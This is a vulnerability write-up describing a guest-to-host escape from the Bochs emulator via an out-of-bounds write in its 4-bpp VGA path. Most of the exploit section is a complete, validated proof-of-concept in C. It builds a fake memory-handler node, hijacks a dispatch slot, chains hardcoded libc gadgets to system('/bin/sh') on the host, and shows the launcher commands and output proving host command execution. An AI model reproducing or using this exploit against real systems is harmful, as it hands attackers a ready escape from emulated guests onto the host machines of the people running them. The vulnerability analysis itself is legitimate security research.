# Escaping Bochs - From a 4-bpp VGA Mismatch to a Shell

*Author: XGPT of ThreatBook*

*How a tiny bounds-check omission in a display adapter turned a VM's VGA window into an arbitrary host read/write — and how a weird handler-call convention, one libc gadget, and a call-stack alignment subtlety turned that into `system("/bin/sh")` on the host.*

> **TL;DR** — Run a program inside Bochs and it can escape to the host. Bochs 3.0.devel (parent of fix `b771a3dc1a52`) has an out-of-bounds write in the VBE 4-bpp planar VGA path: a guest extends its framebuffer window past the 16 MB VRAM allocation and reaches a 256 KB host region that — on this build — contains the emulator's `memory_handlers[]` dispatch array. By crafting a fake memory-handler node inside that window, hijacking one array slot, and abusing the exact call convention of `writePhysicalPage`, a guest runs `system("/bin/sh")` in the Bochs process on the host. The attached PoC is a **plain Linux executable** — boot it in Bochs, it escapes. No harness, no simulation: an unmodified Bochs binary, validated end-to-end (host-side marker + `id` output, repeated runs). Honest caveats up front: it is deterministic only with ASLR off (`setarch -R`), a specific glibc (`2.39-0ubuntu8.8`), and a specific Bochs build + `megs: 32` config; the guest needs port-I/O permission and `/dev/mem` access to two non-RAM pages. Full dependency list in §9.

---

## 1. Background

[**Bochs**](https://bochs.sourceforge.io/) is an open-source, portable x86 *emulator* — it simulates the CPU, chipset, and every peripheral in software inside a single host process, so a "guest" OS runs on an imaginary PC that lives entirely in a normal user process. It is widely used for OS development, firmware research, and testing.

That last property is what makes this interesting: when you run an OS in Bochs, both the guest and the host share one host address space, and every "hardware" resource — memory, ports, DMA — is just a data structure in the Bochs process. A guest bug that lets code touch the *host* side of those structures is a guest-to-host escape.

Bochs implements VGA support in two layers:

- `iodev/display/vga.cc` — VBE and VGA register logic (mode sets, bank handling, and the index/data port pair servicing for `0x1CE/0x1CF` and `0x3CE/0x3CF`)
- `iodev/display/vgacore.cc` — `bx_vgacore_c`, the actual framebuffer memory and the `mem_write()` / `mem_read()` handlers that service guest reads/writes to the legacy VGA window `0xA0000–0xBFFFF`

[Bochs issue #767](https://github.com/bochs-emu/Bochs/issues/767) reported a heap-buffer-overflow (caught by ASan) in `vgacore.cc`, reachable entirely from guest code, in VBE 4-bpp mode. It is a classic "validation in one place, use in another" bug.

---

## 2. The Bug

### 2.1 What the guest can legally do

VBE extended modes are selected through the Bochs VBE interface (`0x01CE` index port, `0x01CF` data port). A guest sets:

- **BPP** = 4 (planar mode `VBE_DISPI_BPP_4`)
- **XRES** = 640, **YRES** = 480
- **BANK** = 63

The bank number selects a 64 KB "bank" of the framebuffer windowed through the legacy VGA aperture. The validation in `vga.cc`:

```cpp
Bit16u num_banks = (Bit16u)((memsize >> 10) / bank_granularity_kb); // 16MB/64KB = 256
if (bpp == VBE_DISPI_BPP_4) num_banks >>= 2;                       // 256 >> 2 = 64
value &= 0x1ff;
if (value < num_banks) {   /* bank 63 passes: 63 < 64 */
    vbe.bank[0] = value;
    ...
    ext_offset = (vbe.bank[0] << 16);   // bank 63 -> 0x3F0000
```

With 16 MB VRAM and 4-bpp planar mode, `num_banks` is 64, so **bank 63 is accepted**. Good.

### 2.2 What actually happens on the next byte write

The guest then writes a byte to the VGA aperture. Inside `bx_vgacore_c::mem_write()`:

```cpp
offset += s.ext_offset;                      // ext_offset = bank * 0x10000 = 0x3F0000
switch (s.graphics_ctrl.write_mode) {
  ...
  if (s.sequencer.map_mask & 0x01) s.memory[(offset << 2) + 0] = ...;
  if (s.sequencer.map_mask & 0x02) s.memory[(offset << 2) + 1] = ...;
  if (s.sequencer.map_mask & 0x04) s.memory[(offset << 2) + 2] = ...;
  if (s.sequencer.map_mask & 0x08) s.memory[(offset << 2) + 3] = ...;
```

With `bank = 63`, the maximum legal guest address `0xBFFFF` gives:

```
max offset = (0xBFFFF & 0x1FFFF) + 0x3F0000 = 0x103FFFC
```

That index (`s.memory[0x103FFFC]`) is **16 MB + 262,140 bytes** past the start of a 16 MB buffer. No bounds check. The guest has walked off the end of the framebuffer allocation by up to ~256 KB.

### 2.3 The PoC from the issue

The issue's reproducer is a tiny real-mode program: set VBE 4-bpp, 640×480, enable, bank 63, then spray `0x41` across `B000:0000–B000:FFFF`. On an ASan build it produces a heap-buffer-overflow at the planar write in `vgacore.cc` (the issue's author cites lines 2183–2189). On a clean `-O2` build it simply segfaults — a guest-triggerable host crash. That alone is a (guest → host) denial of service. The question this article answers is whether it is a **guest → host code-execution** primitive.

---

## 3. From Crash to Primitive: Byte-Exact R/W

The OOB write is not a blunt spray — it is a *byte-exact, byte-granular* write, and it comes with a matching *read*.

**The write.** The planar path writes 4 host bytes per guest byte-write, one per plane, gated by the sequencer `map_mask`:

```
host index   = ((addr & 0x1FFFF) + ext_offset) << 2  +  plane
guest write  ->  writes host byte at (VRAM_end + off),   off = 0..0x3FFFC
```

By setting `map_mask` to a single bit (`0x01`/`0x02`/`0x04`/`0x08`) before each access, the guest writes **exactly one host byte at exactly one host offset**. With the GC registers set to `write_mode 0`, `enable_set_reset 0`, `bitmask 0xFF`, the value is written verbatim.

**The read.** The planar read path in `mem_read()` latches all four planes (`latch[p] = s.memory[(offset<<2) + p]`, `vgacore.cc:1749+`) and the `read_map_select` register (GC index 4) picks which plane comes back on the data bus. So with `read_mode 0` and the right `read_map_select`, a guest byte-read returns **one exact host byte** at the same offsets.

Net result: the guest has

> **arbitrary host memory read/write over the window `[VRAM_end, VRAM_end + 0x40000)` (256 KB), one byte at a time.**

`VRAM_end` is the end of the 16 MB `new Bit8u[16MB]` allocation. For 16 MB, glibc's allocator uses an `mmap`-backed chunk, so the bytes just past it are whatever Bochs allocated next. On this build, that is the interesting part.

---

## 4. Host Memory: What Sits Right Next to VRAM

Under gdb (ASLR off, deterministic):

```
VRAM  (s.memory)          = 0x7ffff33db010
WIN   (VRAM_end)          = 0x7ffff43db010
bx_mem.memory_handlers    = 0x7ffff43dc010   = WIN + 0x1000
```

`bx_mem.memory_handlers` is the heart of Bochs' physical-memory model:

```cpp
BX_MEM_HANDLERS = (1 << 40) >> 20   // 1,048,576 entries
struct memory_handler_struct **memory_handlers;   // 8 MB
```

An 8 MB array of node pointers — one slot per physical MB (40-bit address space), non-NULL where a region has special handling. **The array's first 256 KB falls exactly inside our OOB window**, so we can read *and rewrite* the dispatch table from guest code.

The handler node (`memory/memory-bochs.h:125`):

```c
struct memory_handler_struct {
  struct memory_handler_struct *next;      // +0x00
  void                      *param;        // +0x08
  bx_phy_address             begin;        // +0x10
  bx_phy_address             end;          // +0x18
  Bit16u                     bitmap;       // +0x20
  bool                       overlap;      // +0x22
  memory_handler_t           read_handler; // +0x28
  memory_handler_t           write_handler;// +0x30
  memory_direct_access_handler_t da_handler;// +0x38
};
```

Note the exact layout, because it matters later:

- `overlap` is a **bool at +0x22** (the struct packs `Bit16u` + `bool` + 5 bytes padding before the function pointers).
- `da_handler` is **not** a `memory_handler_t` — it is `memory_direct_access_handler_t`, a different signature that returns a host pointer (used for direct RAM mapping).
- The three function pointers sit at **+0x28 / +0x30 / +0x38**. The fake node in this exploit also uses a field at **+0x60, which is *past the end* of the struct** — it lands in the zero-filled window a bit beyond the node. That works because the window is a clean `mmap` (zeroed at `misc_mem.cc:65`), but it is worth flagging explicitly.

When the guest touches any physical address, Bochs resolves it via `writePhysicalPage` / `readPhysicalPage` (handled regions) or via a direct host-pointer TLB mapping (plain RAM):

```cpp
// writePhysicalPage — exact loop (memory.cc:40+)
memory_handler = memory_handlers[a20addr >> 20];
while (memory_handler) {
  if (memory_handler->write_handler != NULL) {
    if (memory_handler->begin <= a20addr &&
        memory_handler->end >= a20addr &&
        memory_handler->write_handler(a20addr, len, data, memory_handler->param))
      return;                       // first covering handler that returns true wins
  }
  memory_handler = memory_handler->next;
}
```

Two facts worth noting for the exploit's correctness:

1. The loop **returns on the first covering handler whose `write_handler` returns `true`** (a handled region is not passed through the rest of the chain).
2. The **`bitmap` field is never consulted in the write path** — only `begin`/`end` and `write_handler`. The fake node leaves `bitmap` zero and it doesn't matter.

And for TLB fills (`getHostMemAddr`, `misc_mem.cc:789`):

```cpp
memory_handler = memory_handlers[a20addr >> 20];
if (memory_handler && memory_handler->da_handler)
  return memory_handler->da_handler(addr, rw, memory_handler->param);   // host ptr
// else NULL -> no direct mapping -> handler slow path
```

So if we point an array slot at a fake node **we** control (built inside the OOB window), a guest access to the covered range calls our fake node's `read_handler` / `write_handler` / `da_handler`, with arguments we partially control.

---

## 5. Exploitation: The Hard Part

The handler call convention is:

```
rdi = a20addr   (the guest physical address being written: 0..~4 GB)
rsi = len
rdx = data      (pointer to the guest-supplied bytes, host-side)
rcx = param     (we control it: it's fake_node->param; the current exploit leaves it 0)
r14 = node      (the fake node pointer)
```

The obvious move — `write_handler = system@libc`, trigger a write to an address holding `/bin/sh` — **cannot work**. `system` runs on the *host* CPU and reads the *host* memory at `rdi`. But `rdi` is a guest physical address like `0xB8000`, which is unprivileged low memory the Bochs host process doesn't have mapped. `system(0xB8000)` reads unmapped memory → crash.

The string must live at a real **host** address, and `rdi` must equal it. We control:

- `rcx` (= `param`) — a host pointer field in our fake node, so we could put the *address of* the string in it, and
- `rdx` (= `data`) — points at the host buffer holding the guest-written bytes.

So we need a gadget of the form `mov rdi, <controlled-reg>; call ...`, or a one-shot that needs no argument.

| Route | Verdict |
|---|---|
| `write_handler = system`, rdi = guest phys addr | **Dead.** Low host addresses are unmapped. |
| one_gadget (`execve`) | glibc 2.39 one_gadgets carry register/stack constraints we can't satisfy at this call site, plus a stack-alignment problem. |
| `da_handler` fake-TLB → arbitrary host R/W → full chain | Workable (source-verified), but overkill: with ASLR off everything is deterministic and the `write_handler` route reaches code execution in one trigger. |
| gadget `mov rdi, rbx; call [r14+0x60]` | **Chosen.** `rbx` holds `rdx = data` at the call site, and `r14 = node` gives a second, fully-controlled indirect call target. |

The second trap is **stack alignment**. `write_handler` is entered at the handler call site with `rsp ≡ 0 (mod 16)` — the normal state at a `call` boundary. Each `call` pushes a return address, so a chain of **odd** indirect calls reaches its final target with `rsp ≡ 8 (mod 16)`, and an even chain with `rsp ≡ 0`. glibc's `do_system` expects the ABI entry state (`rsp ≡ 8` at function entry), so `system` must be reached through an odd number of calls from the call site:

> call-site `≡ 0` → (odd # of `call`s) → `system` entry `≡ 8`, the ABI-correct state.

Note what this does *not* say: alignment is not what forces the two-gadget chain. A single `call` directly into `system` would already land it at `rsp ≡ 8` (1 call = odd) — the alignment would be fine. The two gadgets exist for the **argument** problem from above: `rdi` must end up pointing at the host-side `/bin/sh`, and the only value we control that points there is `rbx = data` at the call site. So the chain is gadget1 `mov rdi, rbx; call [r14+0x60]` → gadget2 `call [r14+0x28]` → `system`: gadget1 rewrites `rdi` and performs the second call, gadget2 performs the third. Three calls = odd, so `system` is entered at `rsp ≡ 8` — which is exactly what is measured at runtime (`rsp = 0x7fffffffe1c8 ≡ 8`, §8). The odd-call property is satisfied as a by-product of the required two jumps, not a separate constraint.

---

## 6. The Final Chain

### 6.1 The gadgets (glibc 2.39, Ubuntu 24.04)

```
gadget1  = libc + 0x8ed09    mov rdi, rbx ; call [r14 + 0x60]   (inside freopen)
gadget2  = libc + 0x12ffa4   call [r14 + 0x28]                  (inside __towctrans_l)
system   = libc + 0x58750
libc     = 0x7ffff7800000   (setarch -R, deterministic)
```

The calling sequence:

1. Guest writes `"/bin/sh\0"` to guest phys `0xF0000000` (host-side, `rdx = data` points at that 8-byte buffer).
2. `writePhysicalPage` walks `memory_handlers[0xF00]` → our fake node → calls `fake->write_handler(0xF0000000, 8, data, param)` with `rbx = data`, `r14 = fake_node`.
3. gadget1: `rdi = rbx` (→ `"/bin/sh"`), then `call [r14 + 0x60]`.
4. `[r14 + 0x60] = gadget2` → `call [r14 + 0x28]`.
5. `[r14 + 0x28] = system` → `system("/bin/sh")` runs in the Bochs process.

Measured at runtime (gdb, ASLR off): `__libc_system` is entered with `rsp = 0x7fffffffe1c8` ≡ **8 (mod 16)** — the correct ABI entry state — and `rdi = "/bin/sh"`. This matches the "odd number of `call`s" analysis above.

A note on attribution: the binary is stripped (only `dynsym`), so exact symbol ownership of the two borrowed fragments can't be confirmed. The nearest exported symbols are `freopen` (for gadget1) and `__towctrans_l` (for gadget2: `0x12ffa4` is `__towctrans_l+0xcb4`); the argp-family exports start later (`argp_failure` at `0x132570`). Treat both gadgets as *borrowed libc code fragments* whose exact host function is unconfirmed — the offsets are what matter, and they're verified.

### 6.2 Which array slot to hijack

The OOB write is **byte-granular**, so overwriting a pointer takes several separate writes, and the pointer passes through *partial states* during the build:

- `memory_handlers[0]` covers the VGA window itself (`0xA0000–0xBFFFF`). It is **exercised by every OOB write we perform**, so the moment its first byte is corrupted, the *next* write walks a half-built pointer (`0x55ff…`, `0x7f55…`, or heap garbage) → SIGSEGV, or worse, spuriously passes the `begin`/`end`/`write_handler` checks. You can't atomically replace it.
- Any slot for a region **never accessed during the build** is safe. The PoC hijacks `memory_handlers[0xF00]`, which covers guest phys `0xF0000000–0xF00FFFFF` — a non-RAM PCI-hole page. It sits at `WIN + 0x1000 + 0xF00*8 = WIN + 0x8800`, is overwritten as the very last step, and is triggered by a single fresh access. Partial states are harmless. (Bonus: because that page is not RAM, `STRICT_DEVMEM` lets the guest map it through `/dev/mem` for the trigger, and it has no stale TLB mapping.)

### 6.3 Stale TLB — a trap that would silently bypass the handler

The guest RAM region is mapped directly into the host (`tlbEntry->hostPageAddr = getHostMemAddr(...)`), so a write to a *RAM* page can be satisfied by a cached host mapping and **never walk our fake handler**. This is exactly why the trigger is a **non-RAM** page: `0xF0000000` is a PCI-hole page that has no RAM TLB entry and no cached host mapping, so every trigger access is forced down the slow `writePhysicalPage` path. (The fake node also has `da_handler = 0`, so `getHostMemAddr` vetoes re-mapping — a handler-backed region never gets a direct host-pointer mapping.)

### 6.4 `rep movsb` is useless — use MMX

The VGA window has **no host mapping** (it's handler-backed), so Bochs' FastRepMOVSB path vetoes and falls back to per-byte emulated writes — a 512-byte `rep stosb` becomes 512 single-byte `len=1` calls, and `rdx = data` points at a 1-byte buffer. Not useful. A single **`movq` (MMX) store** gives one `len=8` write with `data` = exactly 8 controlled bytes = `"/bin/sh\0"`. That's the trigger.

---

## 7. The Exploit

One C file — that's the whole PoC (§7.1, full source below). Note what the harness is *not*: a minimal Linux kernel, a GRUB ISO, and a serial log are **delivery and visibility only**. They do not simulate the vulnerability, pre-load anything into the host process, or lower the host's defenses. The exploit chain itself is guest code doing guest I/O (VBE/VGA port writes + `/dev/mem`) against the stock, unmodified Bochs binary.

### 7.1 The exploit: a plain Linux executable (the attached PoC)

The entire exploit is a single C file. It is compiled static `-m32`, dropped into an initramfs as `/init`, and booted in Bochs. PID 1 executes it; it escapes. This is the "run a program inside Bochs and it escapes" scenario.

```c
/* ============================================================================
 * Bochs VBE 4bpp OOB -> guest-to-host escape
 * Runs inside a Linux guest as a plain userland binary (PID 1 in an
 * initramfs, root). Uses iopl() to gain ring-3 port-I/O permission and
 * /dev/mem to reach the VGA window and the trigger page.
 *
 * Chain:
 *   1. VBE bpp=4 + bank=63 + VGA planar regs  => byte-exact host R/W over
 *      window WIN=[VRAM_end, VRAM_end+256KB)  (WIN = 0x7ffff43db010, ASLR off)
 *   2. Build fake memory_handler_struct in the window @ WIN+0x30000
 *      (host 0x7ffff440b010):
 *         begin=0xF0000000, end=0xF0000FFF, write_handler=libc gadget
 *         `mov rdi,rbx ; call [r14+0x60]`, [node+0x60]=`call [r14+0x28]`,
 *         [node+0x28]=system@libc  (odd number of calls -> system rsp aligned)
 *   3. Overwrite memory_handlers[0xF00] @ WIN+0x8800 with fake node ptr.
 *      Slot [0xF00] covers phys 0xF0000000-0xF00FFFFF (a non-RAM PCI-hole
 *      page). It is never walked during the build (only the VGA-window slots
 *      are), so partial pointer states are harmless. devmem() can mmap this
 *      page because it is not RAM (STRICT_DEVMEM allows non-RAM pages).
 *   4. Trigger: 8-byte MMX store of "/bin/sh\0" to phys 0xF0000000 via
 *      /dev/mem. writePhysicalPage walks array[0xF00] -> fake node ->
 *      gadget: rdi=rbx=data->"/bin/sh", call [r14+0x60]=system -> host shell.
 *      (fresh page, no stale-TLB hazard; no cr3 reload needed)
 *
 * Addresses (setarch -R, deterministic — measured on this VM):
 *   WIN          = 0x7ffff43db010
 *   fake node    = 0x7ffff440b010  (WIN+0x30000)
 *   array[0xF00] = 0x7ffff43dd810  (WIN+0x8800)
 *   libc base    = 0x7ffff7800000
 *   gadget       = 0x7ffff788ed09  (libc+0x8ed09: mov rdi,rbx ; call [r14+0x60])
 *   system       = 0x7ffff7858750  (libc+0x58750)
 *   /bin/sh      = 0x7ffff79cb42f  (libc+0x1cb42f)   [str carried in .rodata]
 * ==========================================================================*/

#include <errno.h>
#include <fcntl.h>
#include <mmintrin.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/io.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <sys/types.h>
#include <unistd.h>

/* ---- guest physical addresses (linear offsets for /dev/mem) ---- */
/* VGA OOB window: guest phys 0xB0000-0xBFFFF maps to host bytes
 * WIN + 0 .. WIN + 0x3FFFC.  (Guest addr 0xB0000 gives (addr&0x1FFFF)=0x10000,
 * host_idx = (0x10000 + 0x3F0000 + off>>2)<<2 + plane = 0x1000000 + off = WIN+off.) */
#define VGA_WIN_LIN      0xB0000UL     /* the OOB-covering VGA aperture, linear */
#define OOB_PHYS         0xF0000000UL  /* trigger page: non-RAM PCI hole */

#define WIN_BASE         0x7ffff43db010ULL
#define WIN_OFF_SLOT     0x8800ULL            /* memory_handlers[0xF00] = WIN+0x1000 + 0xF00*8 */
#define FAKE_NODE        0x7ffff440b010ULL   /* WIN+0x30000 */

#define GADGET_WH        0x7ffff788ed09ULL   /* mov rdi,rbx ; call [r14+0x60] */
#define GADGET_CALL2     0x7ffff792ffa4ULL   /* call [r14+0x28] */
#define SYSTEM_LIBC      0x7ffff7858750ULL
#define STR_BINSH        0x7ffff79cb42fULL   /* "/bin/sh" in libc (readonly) */

/* host byte offset within the OOB window that a guest access at linear LA hits:
 * host_idx = ((LA & 0x1FFFF) + 0x3F0000) << 2 + plane
 * => off = host_idx - WIN_BASE
 * For a write to (LA & 0x1FFFF) = X:  off = (X + 0x3F0000)<<2 + plane.
 * We express per-target offsets directly (precomputed for the build table). */

/* ---- VGA I/O helpers (need iopl(3) first) ---- */
static inline void vbe_write(uint16_t idx, uint16_t val)
{
    outw(idx, 0x1CE);
    outw(val, 0x1CF);
}
static inline void vga_gc(uint8_t idx, uint8_t val)  /* graphics controller */
{
    outb(idx, 0x3CE);
    outb(val, 0x3CF);
}
static inline void vga_sr(uint8_t idx, uint8_t val)  /* sequencer */
{
    outb(idx, 0x3C4);
    outb(val, 0x3C5);
}

static int devmem_fd = -1;
static void *win_map;   /* mmap of phys 0xB0000..0xBFFFF */
static void *trig_map;  /* mmap of phys 0xF0000000..0xF0000FFF */

static void *devmem_mmap(unsigned long phys, size_t len)
{
    long page = sysconf(_SC_PAGESIZE);
    unsigned long off = phys & ~(page - 1);
    void *m = mmap(NULL, len + (phys - off), PROT_READ | PROT_WRITE, MAP_SHARED,
                   devmem_fd, off);
    if (m == MAP_FAILED) {
        perror("mmap devmem");
        exit(2);
    }
    return (char*)m + (phys - off);
}

/* guest write of one host byte at window offset `off` with value `v`:
 *   guest linear LA = 0xB0000 + (off>>2);  plane = off & 3;  map_mask = 1<<plane
 * The map_mask gates which of the 4 planes is written -> exactly one host byte. */
static void oob_wb(unsigned long off, uint8_t v)
{
    uint8_t plane = off & 3;
    vga_sr(0x02, (uint8_t)(1u << plane));        /* sequencer map mask */
    ((volatile uint8_t*)win_map)[(off >> 2)] = v; /* VGA window byte-write */
}

static void put_qword(unsigned long off, uint64_t v)
{
    for (int i = 0; i < 8; i++)
        oob_wb(off + i, (v >> (8 * i)) & 0xff);
}

/* ---- fake node builder: write only non-zero bytes (window is zeroed mmap) ---- */
static void build_fake_node(void)
{
    put_qword(0x30010, 0xF0000000ULL);              /* begin */
    put_qword(0x30018, 0xF0000FFFULL);              /* end */
    put_qword(0x30028, SYSTEM_LIBC);                /* [r14+0x28] = system  */
    put_qword(0x30030, GADGET_WH);                  /* write_handler        */
    put_qword(0x30060, GADGET_CALL2);               /* [r14+0x60] = call2   */
}

static void hijack_array_slot(void)
{
    put_qword(WIN_OFF_SLOT, FAKE_NODE);         /* array[0xF00] = fake node */
}

int main(void)
{
    printf("[*] Bochs VBE 4bpp OOB exploit\n");
    printf("[*] pid=%d uid=%d euid=%d\n", getpid(), getuid(), geteuid());

    /* 1. port I/O permission for ring-3 */
    if (iopl(3) < 0) {
        perror("iopl");
        return 2;
    }
    printf("[*] iopl(3) ok\n");

    /* 2. /dev/mem */
    /* devtmpfs may not be mounted in the minimal initramfs; create the node
     * (major 1, minor 1) and mount devtmpfs if possible. */
    struct stat st;
    if (stat("/dev/mem", &st) != 0) {
        mkdir("/dev", 0755);
        if (mknod("/dev/mem", S_IFCHR | 0600, makedev(1, 1)) != 0)
            perror("mknod /dev/mem");
    }
    mount("devtmpfs", "/dev", "devtmpfs", 0, NULL);
    devmem_fd = open("/dev/mem", O_RDWR | O_SYNC);
    if (devmem_fd < 0) {
        perror("open /dev/mem");
        return 2;
    }
    printf("[*] /dev/mem ok\n");

    /* 3. VBE 4bpp + planar registers */
    vbe_write(3, 4);        /* BPP */
    vbe_write(1, 640);      /* XRES */
    vbe_write(2, 480);      /* YRES */
    vbe_write(4, 1);        /* ENABLE */
    vbe_write(5, 63);       /* BANK 63 -> ext_offset = 0x3F0000 */
    vga_sr(0x04, 0x06);     /* memory mode 0x06 */
    vga_gc(0x05, 0x00);     /* write mode 0 */
    vga_gc(0x01, 0x00);     /* enable set/reset 0 */
    vga_gc(0x03, 0x00);     /* data rotate 0 */
    vga_gc(0x08, 0xFF);     /* bit mask */
    vga_gc(0x06, 0x01);     /* misc: graphics, A0000-BFFFF */
    printf("[*] VBE/VGA configured\n");

    /* 4. map the VGA window + trigger page through /dev/mem */
    win_map  = devmem_mmap(VGA_WIN_LIN, 0x20000);
    trig_map = devmem_mmap(OOB_PHYS, 0x1000);
    printf("[*] win_map=%p trig_map=%p\n", win_map, trig_map);

    /* 5. build fake node + hijack array[0xF00] */
    build_fake_node();
    hijack_array_slot();
    printf("[*] fake node + array[0xF00] hijacked\n");

    /* 6. trigger: single 8-byte store "/bin/sh\0" to phys 0xF0000000 */
    /*    Must be ONE 64-bit write so writePhysicalPage sees data -> the full
     *    8 bytes "/bin/sh\0".  On i386 a C 64-bit deref compiles to TWO 32-bit
     *    stores (len=4 each -> system("/bin/")!).  Raw MMX movq = one len=8
     *    store.  Requires -mmmx (build script uses it) so clobbering mm0 is ok. */
    const char sh[] = "/bin/sh";
    uint8_t buf[8];
    memset(buf, 0, 8);
    memcpy(buf, sh, 7);                     /* "/bin/sh\0" */
    __asm__ __volatile__(
        "movq (%0), %%mm0\n\t"
        "movq %%mm0, (%1)\n\t"
        "emms\n\t"
        : : "r"(buf), "r"(trig_map)
        : "mm0", "memory");
    __asm__ __volatile__("sfence" ::: "memory");

    printf("[*] trigger written to 0xF0000000\n");
    printf("[*] if you see the host shell prompt, it worked.\n");

    sleep(60);  /* keep the guest alive; the host shell runs via bochs stdin */
    return 0;
}
```

The `put_qword(off, val)` helper is the byte-exact OOB write: it loops `oob_wb(off+i, …)`, each call gating one of the four planes with `sequencer.map_mask` before writing through the `/dev/mem` VGA-window mapping.

**Build & run** (this VM). The guest OS is a minimal 32-bit Linux: a ~3.6 MB `i386` kernel (serial console + initramfs + `/dev/mem`) plus the static exploit as `/init`, packed into a GRUB boot ISO:

```bash
gcc -m32 -static -O2 -mmmx -o exploit guest-exploit.c        # -mmmx for movq
# ... initramfs: exploit -> /init and /bin/exploit, cpio+gzip
grub-mkrescue -o exploit.iso isodir                          # kernel + initrd
```

`guest-bochsrc.txt` is the same vulnerable config as the ground-truth measurement (notably `megs: 32`, which fixes Bochs' allocation order and pins `VRAM_end` to a deterministic host address), plus the CD boot and a guest serial console on `com1: mode=file` so the escape is visible in `serial.out`. The launcher boots Bochs with ASLR disabled and pipes host-shell commands into Bochs' stdin — the escaped `system("/bin/sh")` inherits that stdin, so `touch` and `id` run on the **host**:

```bash
( printf 'touch /tmp/pwned_bochs\nid > /tmp/pwned_id\nexit\n'
  sleep 25 ) | timeout 60 setarch -R /data/bochs-vuln/bochs/bochs -q -f guest-bochsrc.txt
```

Result — host-side markers, two consecutive runs:

```
bochs exit=139                      # SIGSEGV after payload, expected
=== proof ===
-rw-rw-r-- 1 ubuntu ubuntu 0 Sep  1 02:39 /tmp/pwned_bochs
--- /tmp/pwned_id ---
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd)
```

The escaped shell runs as the host user that launched Bochs (`ubuntu`, uid 1000). The attacker runs a program in the guest, and the program climbs out.

---

## 8. Validation

The cleanest proof is on the host, not in the debugger. Run the launcher, then look at `/tmp` — *on the VM*, not inside the guest:

```
00000000000i[      ] using log file /data/guest-form/bochs.log
timeout: the monitored command dumped core
bochs exit=139                       # SIGSEGV — AFTER the payload, expected
=== proof ===
-rw-rw-r-- 1 ubuntu ubuntu 0 Sep  1 05:02 /tmp/pwned_bochs
--- /tmp/pwned_id ---
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd)
--- guest serial tail ---
[    7.144680] Run /init as init process
[*] Bochs VBE 4bpp OOB exploi…          ← exploit's own printf, running in the guest
```

- `touch /tmp/pwned_bochs` ran **on the host** — proof of host command execution.
- `id > /tmp/pwned_id` shows the Bochs process's real host UID.
- The serial tail shows the guest kernel booting, `Run /init as init process`, and the exploit's own banner (`[*] Bochs VBE 4bpp OOB exploi…`) — that line exists **only if the guest program actually ran**, closing the loop that the same process which boots the guest is the one whose `system("/bin/sh")` then wrote the host-side markers.
- The exit-139 `SIGSEGV` happens *after* the payload: once `system` returns, control lands in the borrowed libc fragment we chained (nearest symbol `__towctrans_l`), which has no clean `ret` path behind it. The final fault frame is inside a non-exported libc routine (the binary is stripped to `dynsym`, so the exact name can't be attributed) — it's post-exploitation noise; the marker already exists.
- Repeated independent runs (fresh markers each time, different timestamps) confirm determinism.

Separately, under gdb (during the exploit's development, on the trigger-at-`0x100000` variant of this same chain) each link was confirmed: `writePhysicalPage` dispatched `len=8` with `data → "/bin/sh\0"`, the hijacked `memory_handlers` slot pointed at the exact fake node, and `__libc_system` was entered with `rdi → "/bin/sh"` and `rsp = 0x7fffffffe1c8` ≡ **8 (mod 16)** — the ABI-correct entry state (see §5/§6.1). The attached PoC differs from that variant only in the trigger address and the hijacked slot; the chain is identical, and its end-to-end proof is the host-side markers above.

---

## 9. Dependencies of the Attached PoC (read this before judging severity)

This is a *validated, deterministic* exploit — but it is **not** a turnkey "run anywhere" weapon. It is pinned to a specific, measured environment. The list below separates **hard dependencies** (things the escape's correctness actually depends on) from **convenience harness** (things that merely help run it). That distinction matters: nobody gets to dismiss the escape as "it only works in my lab harness" — the harness is not part of the attack.

### 9.1 Hard dependencies

1. **ASLR must be disabled.** `setarch -R` (or `randomize_va_space=0`). Every address in the PoC is hardcoded — `WIN`, the fake node, the array slot, libc, and both gadgets. The exploit performs **no leaking**. Under ASLR, the 256 KB window holds only glibc-arena and node pointers; their delta to the PIE/libc base varies between runs, so a self-leak appears infeasible without first having a code-address gadget — a chicken-and-egg. ASLR-off is the honest, deliberate choice for a deterministic lab exploit. It is the single biggest gap between the PoC and a "default-config" attack: `randomize_va_space` is on by default on modern Linux. The bug is real regardless; the OOB *read* path (still unpatched, §10) is the obvious route to leak the addresses and close that gap.

2. **A specific libc.** glibc `2.39-0ubuntu8.8` (Ubuntu 24.04). Three offsets are version-locked: `system = libc+0x58750`, gadget1 `= libc+0x8ed09`, gadget2 `= libc+0x12ffa4`. On any other libc these must be recomputed (they're plain file offsets; the Bochs-side layout is otherwise version-independent for the same binary).

3. **A specific Bochs build + config.** The `WIN` base (`VRAM_end = 0x7ffff43db010`) depends on the startup order and sizes of Bochs' big allocations. That means: the vulnerable tree (commit `1acc7f49c716`), this exact build (gcc `-O2`, `--enable-pci --enable-debugger --with-nogui`, PIE), **and** this exact `bochsrc.txt` (notably `megs: 32`). Change any of them — more RAM, a different device set, different ROMs — and `VRAM_end` moves, invalidating the hardcoded window/fake-node/array addresses.

4. **The allocator's layout assumption.** The exploit assumes the 256 KB after `VRAM_end` is a zero-filled, writable region whose first bytes hold `memory_handlers[]` at `WIN+0x1000`. That's how glibc `mmap` chunks behave here. Any change that puts different data at that offset (or a guard page) changes the game.

5. **The fake node is written byte-wise with no read-back.** It works because the window is guaranteed zero-initialized (`mmap`, `misc_mem.cc:65`), so writing only non-zero bytes is sufficient. A dirty/initialized window would need full-field writes.

6. **The trigger must be a single 64-bit write of `"/bin/sh\0"`.** On i386 a C 64-bit store splits into two 32-bit stores → `system("/bin/")`. The PoC uses one MMX `movq` for this reason. This is a quirk of the current payload, not a fundamental constraint.

7. **Guest capabilities.** The trigger runs in the guest and needs (a) **port-I/O permission** so it can drive the VBE/VGA registers (`iopl(3)` is the route used here — ring-0 or real mode need none of that); and (b) **access to two non-RAM physical pages** through `/dev/mem` (the VGA window `0xB0000` and the trigger page `0xF0000000`). Both are non-RAM, so `STRICT_DEVMEM` permits them — the PoC doesn't need RAM-mapping `/dev/mem` access at all. The minimal initramfs creates the device node itself (`mknod`) and mounts `devtmpfs`, so even a bare environment works. How realistic that guest capability is depends on the sandbox, not on this bug.

